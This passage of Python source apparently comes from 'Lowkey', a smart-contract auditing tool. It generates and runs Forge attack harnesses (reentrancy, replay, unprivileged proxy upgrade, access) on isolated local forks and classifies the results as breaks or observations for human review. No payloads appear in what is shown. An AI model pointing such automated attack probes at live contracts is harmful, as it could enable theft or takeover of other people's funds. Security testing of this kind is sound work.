                    [_canonical_abi_type(x) for x in inputs],
                    payload,
                )
                rendered = ", ".join(repr(value) for value in values)
                return f"{signature}: {rendered}"
            except Exception:
                return f"{signature} [selector 0x{selector}]"
        return signature

    return f"Unknown custom error [selector 0x{selector}]"


def _result_from_output(
    host,
    *,
    family: str,
    target: Target,
    function: str | None,
    output: str,
    evidence_path: str | None,
    config: dict[str, Any] | None = None,
) -> AttackResult:
    text_output = str(output or "")
    function_name = _function_name(function or "target call")
    if re.search(r"LOWKEY_FORGE_TIMEOUT\s+true", text_output, flags=re.I):
        return AttackResult(
            family=family,
            contract=target.contract,
            address=target.address,
            function=function,
            status="TIMEOUT",
            summary="Generated Forge harness exceeded the safety timeout. No security conclusion is supported.",
            evidence_path=evidence_path,
            break_condition=False,
            detail={
                "reason_code": "forge_timeout",
                "raw_tail": "\n".join(text_output.splitlines()[-80:]),
            },
        )
    found = re.search(r"LOWKEY_BREAK\s+(true|false)", text_output, flags=re.I)
    is_break = bool(found and found.group(1).lower() == "true")
    structured = "LOWKEY_BREAK_FAMILY" in text_output
    status = "BREAK" if is_break else ("OBSERVED" if structured else "BLOCKED")
    reason_code = "forge_no_lowkey_telemetry" if status == "BLOCKED" else None
    summary = {
        "BREAK": "Concrete break condition reached.",
        "OBSERVED": "Attack executed; no concrete break condition reached.",
        "BLOCKED": "Attack harness did not produce a usable execution result.",
    }[status]
    raw_tail = "\n".join(text_output.splitlines()[-80:])
    target_rejected = bool(re.search(r"TARGET_REJECTED_ATTACK\s+true", text_output, flags=re.I))
    reentry_reached = bool(re.search(r"REENTRY_REACHED\s+true", text_output, flags=re.I))
    target_revert_data = bool(re.search(r"TARGET_REVERT_DATA_PRESENT\s+true", text_output, flags=re.I))
    if structured and family == "proxy":
        upgrade_success = _read_telemetry_bool(text_output, "UPGRADE_CALL_SUCCESS")
        implementation_changed = _read_telemetry_bool(text_output, "IMPLEMENTATION_CHANGED")
        candidate_installed = _read_telemetry_bool(text_output, "CANDIDATE_IMPLEMENTATION_INSTALLED")
        route_confirmed = _read_telemetry_bool(text_output, "DELEGATECALL_ROUTE_CONFIRMED")
        if None in {upgrade_success, implementation_changed, candidate_installed, route_confirmed}:
            status = "BLOCKED"
            is_break = False
            reason_code = "proxy_upgrade_telemetry_missing"
            summary = "The proxy upgrade harness did not emit all required slot-change telemetry; no conclusion is supported."
        elif is_break and upgrade_success and implementation_changed and candidate_installed and route_confirmed:
            status = "BREAK"
            is_break = True
            summary = "An unprivileged local-fork caller installed Lowkey's deployed replacement implementation in the target's EIP-1967 implementation slot."
        else:
            status = "OBSERVED"
            is_break = False
            reason_code = "unprivileged_proxy_upgrade_not_observed"
            summary = (
                "The isolated proxy upgrade probe ran, but an unprivileged caller did not install the replacement implementation "
                "in the EIP-1967 slot. This does not prove every upgrade route is protected."
            )
    elif structured and family in {"replay", "accounting"}:
        setup_success = _read_telemetry_bool(text_output, "SETUP_SUCCESS")
        first_success = _read_telemetry_bool(text_output, "FIRST_SUCCESS")
        second_success = _read_telemetry_bool(text_output, "SECOND_SUCCESS")
        setup_len = _read_telemetry_uint(text_output, "SETUP_RETURNDATA_LENGTH") or 0
        first_len = _read_telemetry_uint(text_output, "FIRST_RETURNDATA_LENGTH") or 0
        second_len = _read_telemetry_uint(text_output, "SECOND_RETURNDATA_LENGTH") or 0
        target_outflow = _read_telemetry_uint(text_output, "TOTAL_TARGET_OUTFLOW")
        decoded_setup = _decode_revert_data(
            host, config, target,
            _extract_console_bytes(text_output, "SETUP_RETURNDATA_LENGTH"),
        )
        decoded_first = _decode_revert_data(
            host, config, target,
            _extract_console_bytes(text_output, "FIRST_RETURNDATA_LENGTH"),
        )
        decoded_second = _decode_revert_data(
            host, config, target,
            _extract_console_bytes(text_output, "SECOND_RETURNDATA_LENGTH"),
        )
        function_name = _function_name(function or "target call")
        asset_getter_discovered = _read_telemetry_bool(text_output, "ASSET_GETTER_DISCOVERED")
        asset_tracking_available = _read_telemetry_bool(text_output, "ASSET_TRACKING_AVAILABLE")
        approval_attempted = _read_telemetry_bool(text_output, "TOKEN_APPROVAL_ATTEMPTED")
        approval_success = _read_telemetry_bool(text_output, "TOKEN_APPROVAL_SUCCESS")
        if asset_getter_discovered is True and asset_tracking_available is False:
            status = "BLOCKED"
            reason_code = "asset_getter_unavailable"
            summary = "The discovered asset getter did not return a usable deployed token contract; token-backed setup was not evaluated."
        elif approval_attempted is True and approval_success is False:
            status = "BLOCKED"
            reason_code = "token_approval_failed"
            summary = "The token approval attempt failed, including the optional-return/reset-and-retry path; token-backed setup was not evaluated."
        elif setup_success is False:
            status = "LAB_ISSUE"
            reason_code = "setup_call_reverted"
            reason = decoded_setup or (
                "No revert data was returned."
                if not setup_len
                else f"Revert data length: {setup_len} bytes."
            )
            summary = (
                f"Target rejected the setup call before the {family} probe could establish its intended state. "
                f"{reason}"
            )
            if re.search(r"invalidagreement", text_output, re.I) or "invalidagreement" in str(reason).lower():
                status = "LAB_ISSUE"
                summary = (
                    "Lab/fixture issue: the setup path reverted with InvalidAgreement before "
                    f"the {family} behavior could be tested. {reason}"
                )
        elif first_success is False:
            # A rejected call with concrete revert evidence was executed and observed.
            # Keep BLOCKED only when the probe produced no evidence that the target handled it.
            status = "OBSERVED" if (decoded_first or first_len or target_revert_data) else "BLOCKED"
            if status == "BLOCKED":
                reason_code = "target_rejected_without_revert_evidence"
            reason = decoded_first or (
                "No revert data was returned."
                if not first_len
                else f"Revert data length: {first_len} bytes."
            )
            flow = (
                f"Target rejected the first {function_name} attempt before value movement."
                if target_outflow in {None, 0}
                else f"Target rejected the first {function_name} attempt."
            )
            summary = f"{flow} {reason}"
        elif second_success is False:
            reason = decoded_second or (
                "No revert data was returned."
                if not second_len
                else f"Revert data length: {second_len} bytes."
            )
            summary = (
                f"First {function_name} attempt succeeded; the repeat attempt was rejected. "
                f"No repeat break was demonstrated. {reason}"
            )

    elif (
        structured
        and family == "reentrancy"
        and any(
            marker in text_output
            for marker in (
                "SETUP_FUNCTION_DISCOVERED",
                "ASSET_GETTER_DISCOVERED",
                "TOKEN_APPROVAL_ATTEMPTED",
            )
        )
    ):
        setup_discovered = _read_telemetry_bool(text_output, "SETUP_FUNCTION_DISCOVERED")
        setup_success = _read_telemetry_bool(text_output, "TARGET_SETUP_SUCCESS")
        setup_len = _read_telemetry_uint(text_output, "TARGET_SETUP_RETURNDATA_LENGTH") or 0
        asset_getter_discovered = _read_telemetry_bool(text_output, "ASSET_GETTER_DISCOVERED")
        asset_tracking_available = _read_telemetry_bool(text_output, "ASSET_TRACKING_AVAILABLE")
        approval_attempted = _read_telemetry_bool(text_output, "TOKEN_APPROVAL_ATTEMPTED")
        approval_success = _read_telemetry_bool(text_output, "TOKEN_APPROVAL_SUCCESS")
        if asset_getter_discovered is True and asset_tracking_available is False:
            status = "BLOCKED"
            reason_code = "asset_getter_unavailable"
            summary = "The discovered asset getter did not return a usable deployed token contract; token-backed setup was not evaluated."
        elif approval_attempted is True and approval_success is False:
            status = "BLOCKED"
            reason_code = "token_approval_failed"
            summary = "The token approval attempt failed, including the optional-return/reset-and-retry path; token-backed setup was not evaluated."
        elif setup_discovered is True and setup_success is False:
            status = "LAB_ISSUE"
            reason_code = "setup_call_reverted"
            setup_revert = _decode_revert_data(
                host, config, target,
                _extract_console_bytes(text_output, "TARGET_SETUP_RETURNDATA_LENGTH"),
            )
            summary = (
                "Target rejected the generated setup call before reentrancy could be evaluated. "
                + (setup_revert or ("No revert data was returned." if not setup_len else f"Revert data length: {setup_len} bytes."))
            )
        elif target_rejected and not reentry_reached:
            summary = (
                "Target rejected the attack before the callback boundary. "
                + ("Revert data was returned; inspect the ABI/reason." if target_revert_data
                   else f"No revert data was returned; inspect {function_name}'s guards/preconditions.")
            )
    elif structured and target_rejected and not reentry_reached:
        summary = (
            "Target rejected the attack before the callback boundary. "
            + ("Revert data was returned; inspect the ABI/reason." if target_revert_data
               else f"No revert data was returned; inspect {function_name}'s guards/preconditions.")
        )
    elif not structured and raw_tail:
        # A generated harness can fail to compile or execute before emitting
        # Lowkey markers. Preserve the real tool error instead of hiding it behind
        # a generic "BLOCKED" message.
        summary = f"Forge produced no Lowkey telemetry. Last output: {raw_tail}"
    detail = {
        "raw_tail": raw_tail,
    }
    if structured and family == "proxy":
        detail["proxy_upgrade_probe"] = {
            "upgrade_call_success": _read_telemetry_bool(text_output, "UPGRADE_CALL_SUCCESS"),
            "implementation_changed": _read_telemetry_bool(text_output, "IMPLEMENTATION_CHANGED"),
            "candidate_implementation_installed": _read_telemetry_bool(text_output, "CANDIDATE_IMPLEMENTATION_INSTALLED"),
            "delegatecall_route_confirmed": _read_telemetry_bool(text_output, "DELEGATECALL_ROUTE_CONFIRMED"),
            "before_implementation": _extract_console_bytes(text_output, "BEFORE_IMPLEMENTATION"),
            "after_implementation": _extract_console_bytes(text_output, "AFTER_IMPLEMENTATION"),
            "scope": "isolated Forge fork of the selected Anvil RPC",
        }
    if reason_code:
        detail["reason_code"] = reason_code
    if structured and family in {"replay", "accounting"}:
        detail.update({
            "setup_revert": _decode_revert_data(
                host, config, target,
                _extract_console_bytes(text_output, "SETUP_RETURNDATA_LENGTH"),
            ),
            "first_revert": _decode_revert_data(
                host, config, target,
                _extract_console_bytes(text_output, "FIRST_RETURNDATA_LENGTH"),
            ),
            "second_revert": _decode_revert_data(
                host, config, target,
                _extract_console_bytes(text_output, "SECOND_RETURNDATA_LENGTH"),
            ),
        })
    return AttackResult(
        family=family,
        contract=target.contract,
        address=target.address,
        function=function,
        status=status,
        summary=summary,
        evidence_path=evidence_path,
        break_condition=is_break,
        detail=detail,
    )


def _write_harness(host, name: str, body: str) -> str:
    # Generated probes live in a dedicated disposable subtree. The campaign
    # removes them after execution so they cannot silently become part of the
    # project's normal Forge suite.
    path = (
        _root(host) / "test" / ".lowkey"
        / f"Lowkey_Break_{_slug(name)}_{hashlib.sha1(body.encode()).hexdigest()[:10]}.t.sol"
    )
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body, encoding="utf-8")
    return str(path)


def _archive_harness(host, harness: str) -> str | None:
    source = Path(harness)
    if not source.is_file():
        return None
    archive = _break_root(host) / "harnesses"
    archive.mkdir(parents=True, exist_ok=True)
    destination = archive / source.name
    try:
        destination.write_text(source.read_text(encoding="utf-8"), encoding="utf-8")
        return str(destination)
    except OSError:
        return None


def _cleanup_generated_harnesses(host):
    root = _root(host) / "test" / ".lowkey"
    if not root.is_dir():
        return
    for path in root.glob("Lowkey_Break_*.t.sol"):
        try:
            path.unlink()
        except OSError:
            pass
    try:
        root.rmdir()
    except OSError:
        pass


def _record_break(host, result: AttackResult):
    payload = asdict(result)
    path = _write_json(
        host,
        f"break_{result.family}_{result.contract}_{result.function or 'system'}",
        payload,
    )
    payload["evidence_path"] = str(path)
    event_name = "break-simulated" if result.status == "SIMULATED_BREAK" else ("break-found" if result.break_condition else "break-observation")
    _emit(host, event_name, result.summary, payload)

    if result.break_condition:
        # Local execution is a candidate; only a human-reviewed proof can confirm it.
        try:
            signal = {
                "category": "break",
                "tool": "break",
                "check": f"BREAK-{result.family.upper()}",
                "title": f"Break condition: {ATTACK_FAMILIES.get(result.family, {}).get('title', result.family)}",
                "impact": "Unknown",
                "confidence": "Observed in local simulation; fidelity review required",
                "file": "",
                "line": None,
                "function": result.function,
                "description": result.summary,
                "meaning": ATTACK_FAMILIES.get(result.family, {}).get("basis", ""),
                "why": "A generated adversarial harness reached an explicit behavioral break condition on the isolated local execution.",
                "next": "Review the fidelity ledger, then reproduce on a block-pinned fork without synthetic state changes before assigning severity or confirming impact.",
                "provenance": [
                    "Immunefi common vulnerability taxonomy",
                    "Immunefi public bug-fix reviews",
                    "Cyfrin CodeHawks public contest submissions",
                    "Solodit public finding taxonomy",
                ],
                "verification_status": "OBSERVED",
                "verification": {
                    "status": "OBSERVED",
                    "mode": "stateful-break-simulation",
                    "evidence": [str(path)],
                    "human_review_required": True,
                    "fidelity": result.detail.get("fidelity"),
                },
                "status": "open",
            }
            host.audit_context.add_signal(signal, _root(host))
        except Exception:
            pass
    return str(path)


def _encoded_setup_call(host, config, target: Target, setup_function, setup_params, asset_signature):
    """Pre-encode setup calldata for recursive ABI types.

    A simple single-uint token deposit remains runtime-encoded so its amount can
    use verified token decimals. All other setup shapes use the same Cast-backed
    ABI encoder as ordinary target calls.
    """
    if not setup_function:
        return None
    if (
        asset_signature
        and len(setup_params) == 1
        and re.fullmatch(r"uint(?:8|16|24|32|40|48|56|64|72|80|88|96|104|112|120|128|136|144|152|160|168|176|184|192|200|208|216|224|232|240|248|256)?",
                         str(setup_params[0].get("type") or "").lower())
    ):
        return None
    values = _setup_argument_samples(setup_params, ABI_ADDRESS_SENTINEL)
    calldata, error = _encode_call(host, config, target, setup_function, values)
    if not calldata:
        raise ValueError("Could not ABI-encode the discovered setup function: " + str(error or "unknown encoder error"))
    return calldata


def _run_family(host, config, rpc: str, target: Target, fn: dict[str, Any], family: str, opts, rng, project_info: dict[str, Any] | None = None) -> AttackResult:
    signature = _format_signature(fn, host)
    name = _function_name(signature)
    project_info = project_info or _project_break_context(host)
    if family == "access":
        source = _source_function_body(project_info, name, target)
        contract_source = _source_function_body(project_info, "__contract_source__", target)
        if not source and name.lower() in {"receive", "fallback"}:
            source = _special_entry_source(contract_source, name)
        authority = _authority_assignment(source, _authority_principal_names(contract_source))
        if authority:
            return _run_authority_write_probe(host, config, rpc, target, fn, opts, rng, project_info)
    runner = _evm_runner(project_info, _root(host))
    if runner != "foundry" and family in {"replay", "accounting", "access", "boundary", "time"}:
        return _run_simple_evm_family(host, config, rpc, target, fn, family, opts, rng)

    modes = ["normal", "one", "zero", "max"]
    mode = "one" if family in {"reentrancy", "replay", "accounting"} else modes[rng.randrange(len(modes))]
    special_entry = name.lower() in {"receive", "fallback"} or bool(fn.get("_lowkey_special_entry"))
    if special_entry:
        # Solidity receive()/fallback() are not ordinary ABI functions. Empty
        # calldata is the correct entry for receive and a valid fallback probe.
        values = []
        calldata, error = "0x", None
    else:
        values = _make_value(
            host, fn, rng, mode, config,
            fallback_address=ABI_ADDRESS_SENTINEL,
        )
        calldata, error = _encode_call(host, config, target, fn, values)
    if not calldata:
        return AttackResult(
            family=family,
            contract=target.contract,
            address=target.address,
            function=signature,
            status="BLOCKED",
            summary=f"Could not encode a generic call: {error}",
            detail={"reason_code": "call_encoding_failed", "error": str(error or "")},
        )

    value = _payable_value(fn, opts, "small")
    seed_fund = opts.get("fund_target")
    setup_reasoning = None

    if family in {"replay", "accounting"}:
        try:
            all_functions = _discover_functions(host, config, target)
            setup_function = _find_setup_function(all_functions)
            setup_reasoning = (setup_function or {}).get("_lowkey_setup_reasoning")
            setup_signature = _format_signature(setup_function) if setup_function else None
            setup_params = list(setup_function.get("inputs") or []) if setup_function else []
            setup_payable = bool(setup_function and str(setup_function.get("stateMutability") or "").lower() == "payable")
            entitlement_signature = _find_entitlement_getter_signature(all_functions)
            asset_signature = _find_asset_getter_signature(all_functions)
            setup_calldata = _encoded_setup_call(
                host, config, target, setup_function, setup_params, asset_signature
            )
        except ValueError as error:
            reason = str(error)
            return AttackResult(
                family, target.contract, target.address, signature, "BLOCKED", reason,
                detail={
                    "reason_code": "unsupported_abi",
                    "refusal": _refusal_payload(
                        target, family, "unsupported_abi", reason, signature
                    ),
                },
            )
        except Exception as error:
            return AttackResult(
                family, target.contract, target.address, signature, "BLOCKED",
                f"Could not inspect target ABI for setup/entitlement/asset discovery: {error}",
                detail={
                    "reason_code": "abi_discovery_failed",
                    "error_type": type(error).__name__,
                    "error": str(error),
                },
            )
        body = _render_repeat_test(
            target,
            fn,
            signature,
            values,
            value,
            family,
            seed_fund,
            setup_signature=setup_signature,
            entitlement_signature=entitlement_signature,
            asset_signature=asset_signature,
            setup_params=setup_params,
            setup_payable=setup_payable,
            payload_calldata=calldata,
            setup_calldata=setup_calldata,
        )
    elif family == "access":
        body = _render_access_test(
            target,
            signature,
            calldata,
            value,
            break_on_success=bool(PRIVILEGED_RE.search(name)),
        )
    elif family == "boundary":
        zero_values = _make_value(
            host, fn, rng, "zero", fallback_address=ABI_ADDRESS_SENTINEL
        )
        max_values = _make_value(
            host, fn, rng, "max", fallback_address=ABI_ADDRESS_SENTINEL
        )
        zero_data, zero_error = _encode_call(host, config, target, fn, zero_values)
        max_data, max_error = _encode_call(host, config, target, fn, max_values)
        if not zero_data or not max_data:
            reason = zero_error or max_error or "could not encode edge values"
            return AttackResult(
                family, target.contract, target.address, signature, "BLOCKED", reason,
                detail={"reason_code": "edge_call_encoding_failed"},
            )
        body = _render_boundary_test(target, signature, zero_data, max_data, value)
    elif family == "time":
        body = _render_time_test(target, signature, calldata, value)
    elif family == "reentrancy":
        try:
            all_functions = _discover_functions(host, config, target)
            setup_function = _find_setup_function(all_functions)
            setup_signature = _format_signature(setup_function) if setup_function else None
            setup_params = list(setup_function.get("inputs") or []) if setup_function else []
            setup_payable = bool(setup_function and str(setup_function.get("stateMutability") or "").lower() == "payable")
            entitlement_signature = _find_entitlement_getter_signature(all_functions)
            asset_signature = _find_asset_getter_signature(all_functions)
            setup_calldata = _encoded_setup_call(
                host, config, target, setup_function, setup_params, asset_signature
            )
            body = _render_reentrancy_test(
                target,
                fn,
                signature,
                values,
                opts.get("depth", 3),
                setup_signature,
                seed_fund=seed_fund,
                entitlement_signature=entitlement_signature,
                setup_params=setup_params,
                setup_payable=setup_payable,
                asset_signature=asset_signature,
                payload_calldata=calldata,
                setup_calldata=setup_calldata,
            )
        except ValueError as error:
            return AttackResult(
                family, target.contract, target.address, signature, "BLOCKED", str(error),
                detail={"reason_code": "unsupported_abi"},
            )
        except Exception as error:
            return AttackResult(
                family, target.contract, target.address, signature, "BLOCKED",
                f"Could not inspect target ABI for setup/entitlement/asset discovery: {error}",
                detail={
                    "reason_code": "abi_discovery_failed",
                    "error_type": type(error).__name__,
                    "error": str(error),
                },
            )
    elif family == "upgrade":
        body = _render_access_test(
            target,
            signature,
            calldata,
            value,
            break_on_success=bool(UPGRADE_RE.search(name)),
        )
    elif family == "proxy":
        input_types = [str(item.get("type") or "").lower() for item in (fn.get("inputs") or [])]
        if opts.get("proxy_address"):
            if name.lower() == "upgrade" and input_types == ["address", "address"]:
                body = _render_proxy_admin_upgrade_test(target, opts["proxy_address"], signature)
                values = [opts["proxy_address"], "LOWKEY_REPLACEMENT_IMPLEMENTATION"]
                calldata = "ABI_ENCODED_IN_SOLIDITY_HARNESS"
            elif name.lower() == "upgradeandcall" and input_types == ["address", "address", "bytes"]:
                body = _render_proxy_admin_upgrade_test(target, opts["proxy_address"], signature)
                values = [opts["proxy_address"], "LOWKEY_REPLACEMENT_IMPLEMENTATION", "0x"]
                calldata = "ABI_ENCODED_IN_SOLIDITY_HARNESS"
            else:
                return AttackResult(
                    family, target.contract, target.address, signature, "BLOCKED",
                    "ProxyAdmin mode supports only upgrade(address,address) or upgradeAndCall(address,address,bytes); pass the proxy with --proxy-address.",
                    detail={"reason_code": "unsupported_proxy_admin_upgrade_shape"},
                )
        elif name.lower() not in {"upgradeto", "upgradetoandcall"} or not input_types or input_types[0] != "address":
            return AttackResult(
                family, target.contract, target.address, signature, "BLOCKED",
                "The executable proxy adapter currently supports standard upgradeTo(address) and upgradeToAndCall(address,bytes) entrypoints only.",
                detail={"reason_code": "unsupported_proxy_upgrade_shape"},
            )
        if not opts.get("proxy_address") and name.lower() == "upgradeto" and len(input_types) != 1:
            return AttackResult(
                family, target.contract, target.address, signature, "BLOCKED",
                "upgradeTo is supported only with the standard (address) ABI shape.",
                detail={"reason_code": "unsupported_proxy_upgrade_shape"},
            )
        if not opts.get("proxy_address") and name.lower() == "upgradetoandcall" and (len(input_types) != 2 or input_types[1] != "bytes"):
            return AttackResult(
                family, target.contract, target.address, signature, "BLOCKED",
                "upgradeToAndCall is supported only with the standard (address,bytes) ABI shape.",
                detail={"reason_code": "unsupported_proxy_upgrade_shape"},
            )
        if not opts.get("proxy_address") and name.lower() == "upgradetoandcall":
            # Empty migration calldata avoids inventing an initializer selector or
            # random payload. The probe tests authorization and implementation routing.
            calldata = (
                calldata[:10]
                + ("0" * 24) + ABI_ADDRESS_SENTINEL[2:].lower()
                + f"{64:064x}"
                + f"{0:064x}"
            )
            values = [ABI_ADDRESS_SENTINEL, "0x"]
        if not opts.get("proxy_address"):
            body = _render_proxy_upgrade_test(target, signature, calldata, value)
    elif family in {"callback", "signature", "dos", "oracle", "economic", "erc20", "storage"}:
        # Generic success is only an observation. These families need a
        # protocol-specific invariant before Lowkey may call it a BREAK.
        body = _render_access_test(target, signature, calldata, value, break_on_success=False)
    else:
        return AttackResult(
            family, target.contract, target.address, signature, "BLOCKED", "Unknown family.",
            detail={"reason_code": "unknown_attack_family"},
        )

    harness = _write_harness(host, f"{target.contract}_{name}_{family}", body)

    # The optional target funding is scoped to the Forge fork and therefore cannot
    # persist into the user's Anvil node.
    try:
        completed = _forge_run(host, config, harness, rpc, project_info)
        output = "\n".join(
            x for x in (completed.stdout or "", completed.stderr or "") if x
        )
    except Exception as exc:
        try:
            Path(harness).unlink(missing_ok=True)
        except OSError:
            pass
        return AttackResult(
            family, target.contract, target.address, signature, "BLOCKED",
            f"Forge execution failed to start: {exc}",
            detail={"reason_code": "forge_execution_error", "harness": harness},
        )

    archive_path = _archive_harness(host, harness)
    fidelity = None
    try:
        try:
            import godmode as godmode_module
        except ImportError:
            from lowkey import godmode as godmode_module
        fidelity_path = archive_path or harness
        fidelity_source = Path(fidelity_path).read_text(encoding="utf-8", errors="replace")
        fidelity = godmode_module.analyze_harness_fidelity(fidelity_source, fidelity_path)
    except Exception as fidelity_error:
        fidelity = {
            "classification": "UNAVAILABLE",
            "confirmation_eligible": False,
            "proof_gaps": [f"Automatic harness fidelity scan failed: {fidelity_error}"],
        }
    evidence = {
        "family": family,
        "target": asdict(target),
        "proxy_address": opts.get("proxy_address") if family == "proxy" else None,
        "function": signature,
        "values": values,
        "calldata": calldata,
        "call_value": value,
        "forge_returncode": completed.returncode,
        "harness": archive_path or harness,
        "harness_archive": archive_path,
        "fidelity": fidelity,
        "output_tail": "\n".join(output.splitlines()[-160:]),
        "generated_at": time.time(),
        "research_basis": ATTACK_FAMILIES.get(family, {}),
        "setup_reasoning": setup_reasoning,
        "project_detection": {
            "kind": (project_info or {}).get("kind"),
            "break_backend": (project_info or {}).get("break_backend"),
            "languages": (project_info or {}).get("languages", {}),
            "stacks": (project_info or {}).get("stacks", []),
            "language_features": _language_features(_root(host), project_info or {}),
        },
    }
    evidence_path = _write_json(host, f"experiment_{target.contract}_{name}_{family}", evidence)

    result = _result_from_output(
        host,
        family=family,
        target=target,
        function=signature,
        output=output,
        evidence_path=str(evidence_path),
        config=config,
    )
    result.detail = result.detail or {}
    result.detail["harness"] = archive_path or harness
    result.detail["harness_archive"] = archive_path
    result.detail["forge_returncode"] = completed.returncode
    result.detail["fidelity"] = fidelity
    if family == "proxy" and opts.get("proxy_address"):
        result.detail["proxy_address"] = opts["proxy_address"]
        result.detail["authority_target"] = target.address

    # Generated harnesses are always disposable in the project test tree. The
    # archived copy under .audit/break/harnesses remains available for review.
    try:
        Path(harness).unlink(missing_ok=True)
    except OSError:
        pass
    return result


_TERMINAL_PROBE_REASON_CODES = {
    "no_authority_assignment",
    "authority_getter_unavailable",
    "authority_probe_error",
    "authority_change_not_observed",
    "no_unprivileged_actor",
    "call_encoding_failed",
    "edge_call_encoding_failed",
    "forge_execution_error",
    "forge_no_lowkey_telemetry",
    "setup_call_reverted",
    "unsupported_abi",
    "unsupported_proxy_upgrade_shape",
    "proxy_upgrade_telemetry_missing",
}


def _probe_is_terminal(result: AttackResult, fn: dict[str, Any] | None = None) -> bool:
    """Retire unchanged failures without disabling fuzzing of parameterized calls."""
    if result.status in {"BLOCKED", "LAB_ISSUE", "TIMEOUT", "SKIPPED"}:
        return True
    reason_code = str((result.detail or {}).get("reason_code") or "")
    if reason_code in _TERMINAL_PROBE_REASON_CODES:
        return True
    if result.status == "OBSERVED":
        if (
            "Target rejected the first" in result.summary
            or "Target rejected the attack before the callback boundary" in result.summary
        ):
            return True
        # No-input functions have no ABI values to mutate between rounds.
        # Parameterized functions remain eligible for new generated inputs.
        if "no concrete break condition reached" in result.summary.lower():
            return not bool((fn or {}).get("inputs"))
    return False


def _safe_run_family(host, config, rpc, target, fn, family, opts, rng, project_info=None) -> AttackResult:
    """Run one attack family without allowing a generator failure to abort the campaign."""
    try:
        return _run_family(host, config, rpc, target, fn, family, opts, rng, project_info)
    except Exception as exc:
        signature = _format_signature(fn, host)
        return AttackResult(
            family=family,
            contract=target.contract,
            address=target.address,
            function=signature,
            status="BLOCKED",
            summary=f"Attack generator failed safely: {exc}",
            detail={
                "reason_code": "generator_error",
                "error_type": type(exc).__name__,
                "error": str(exc),
            },
        )

def _solidity_contract_source(source: str, contract_name: str) -> str:
    """Return exactly one named Solidity contract/interface/library block."""
    name = str(contract_name or "").strip()
    if not source or not name or name.lower() in {"target", "unknown"}:
        return ""
    matcher = re.compile(
        r"\b(?:abstract\s+)?(?:contract|interface|library)\s+"
        + re.escape(name)
        + r"\b[^{};]*\{"
    )
    matches = list(matcher.finditer(source))
    if len(matches) != 1:
        return ""
    match = matches[0]
    open_brace = match.end() - 1
    depth = 0
    quote = None
    escaped = False
    line_comment = False
    block_comment = False
    index = open_brace
    while index < len(source):
        char = source[index]
        following = source[index + 1] if index + 1 < len(source) else ""
        if line_comment:
            if char == "\n":
                line_comment = False
        elif block_comment:
            if char == "*" and following == "/":
                block_comment = False
                index += 1
        elif quote:
            if escaped:
                escaped = False
            elif char == "\\":
                escaped = True
            elif char == quote:
                quote = None
        elif char == "/" and following == "/":
            line_comment = True
            index += 1
        elif char == "/" and following == "*":
            block_comment = True
            index += 1
        elif char in {"'", '"'}:
            quote = char
        elif char == "{":
            depth += 1
        elif char == "}":
            depth -= 1
            if depth == 0:
                return source[match.start():index + 1]
        index += 1
    return ""


def _source_function_body(
    project_info: dict[str, Any] | None,
    function_name: str,
    target: Target | None = None,
) -> str:
    """Return source for this target/function; avoid cross-contract name collisions."""
    info = project_info or {}
    root_value = info.get("root")
    if not root_value or not function_name:
        return ""
    root = Path(str(root_value)).expanduser()
    if not root.is_dir():
        return ""

    excluded = {
        ".git", ".audit", ".venv", "venv", "node_modules", "lib", "vendor",
        "out", "cache", "build", "test", "tests", "script", "scripts",
        "fixtures", "mocks", "mock",
    }
    try:
        candidates = sorted(
            path for path in root.rglob("*")
            if path.is_file()
            and path.suffix.lower() in {".sol", ".vy"}
            and not any(part.lower() in excluded for part in path.relative_to(root).parts[:-1])
        )

        # Prefer the artifact's sourceName when available; Foundry artifacts can
        # identify the exact source even when several contracts expose the same method.
        artifact_source = None
        if target and target.artifact:
            artifact_path = Path(str(target.artifact)).expanduser()
            if not artifact_path.is_absolute():
                artifact_path = (root / artifact_path).resolve()
            try:
                artifact_data = json.loads(artifact_path.read_text(encoding="utf-8"))
                source_name = artifact_data.get("sourceName") if isinstance(artifact_data, dict) else None
                if not source_name and isinstance(artifact_data, dict):
                    metadata = artifact_data.get("metadata")
                    if isinstance(metadata, str):
                        metadata = json.loads(metadata)
                    compilation_target = (
                        ((metadata or {}).get("settings") or {}).get("compilationTarget") or {}
                        if isinstance(metadata, dict) else {}
                    )
                    source_name = next(iter(compilation_target), None)
                if source_name:
                    candidate = (root / str(source_name)).resolve()
                    if candidate.is_relative_to(root) and candidate.is_file():
                        artifact_source = candidate
            except (OSError, ValueError, json.JSONDecodeError):
                artifact_source = None

        if artifact_source:
            candidates = [artifact_source]
        elif target and str(target.contract or "").lower() in {"", "target", "unknown"}:
            # An ABI alias like "target" is not a source identity. Do not infer
            # that a same-named method elsewhere in this workspace belongs to it.
            return ""
        elif target and target.contract:
            contract_match = re.compile(
                r"\b(?:contract|interface|library)\s+" + re.escape(str(target.contract)) + r"\b"
            )
            scoped = []
            for path in candidates:
                try:
                    text = path.read_text(encoding="utf-8", errors="ignore")
                except OSError:
                    continue
                if path.suffix.lower() == ".sol":
                    if contract_match.search(text):
                        scoped.append(path)
                elif path.stem.lower() == str(target.contract).lower():
                    scoped.append(path)
            candidates = scoped

        matched_bodies: list[str] = []
        for path in candidates[:1500]:
            try:
                if path.stat().st_size > 2_000_000:
                    continue
                source = path.read_text(encoding="utf-8", errors="ignore")
            except OSError:
                continue

            if path.suffix.lower() == ".vy":
                matcher = re.compile(
                    r"(?m)^(?P<indent>[ \t]*)def\s+" + re.escape(function_name) + r"\s*\("
                )
                lines = source.splitlines(keepends=True)
                for match in matcher.finditer(source):
                    line_index = source.count("\n", 0, match.start())
                    if line_index >= len(lines):
                        continue
                    function_indent = len(match.group("indent").expandtabs(8))
                    start_line = line_index
                    while start_line > 0 and lines[start_line - 1].lstrip().startswith("@"):
                        start_line -= 1
                    end_line = line_index + 1
                    while end_line < len(lines):
                        line = lines[end_line]
                        stripped = line.strip()
                        if not stripped or stripped.startswith("#"):
                            end_line += 1
                            continue
                        indent = len(line) - len(line.lstrip(" \t"))
                        if indent <= function_indent:
                            break
                        end_line += 1
                    matched_bodies.append("".join(lines[start_line:end_line]))
                continue

            if target and target.contract:
                scoped_source = _solidity_contract_source(source, target.contract)
                if scoped_source:
                    source = scoped_source

            if function_name == "__contract_source__":
                matched_bodies.append(source)
                continue
            if function_name.lower() in {"receive", "fallback"}:
                matcher = re.compile(
                    r"\b" + re.escape(function_name) + r"\s*\([^{};]*\)[^;{}]*(?=\{)"
                )
            else:
                matcher = re.compile(r"\bfunction\s+" + re.escape(function_name) + r"\s*\(")
            for match in matcher.finditer(source):
                open_brace = source.find("{", match.end())
                semicolon = source.find(";", match.end())
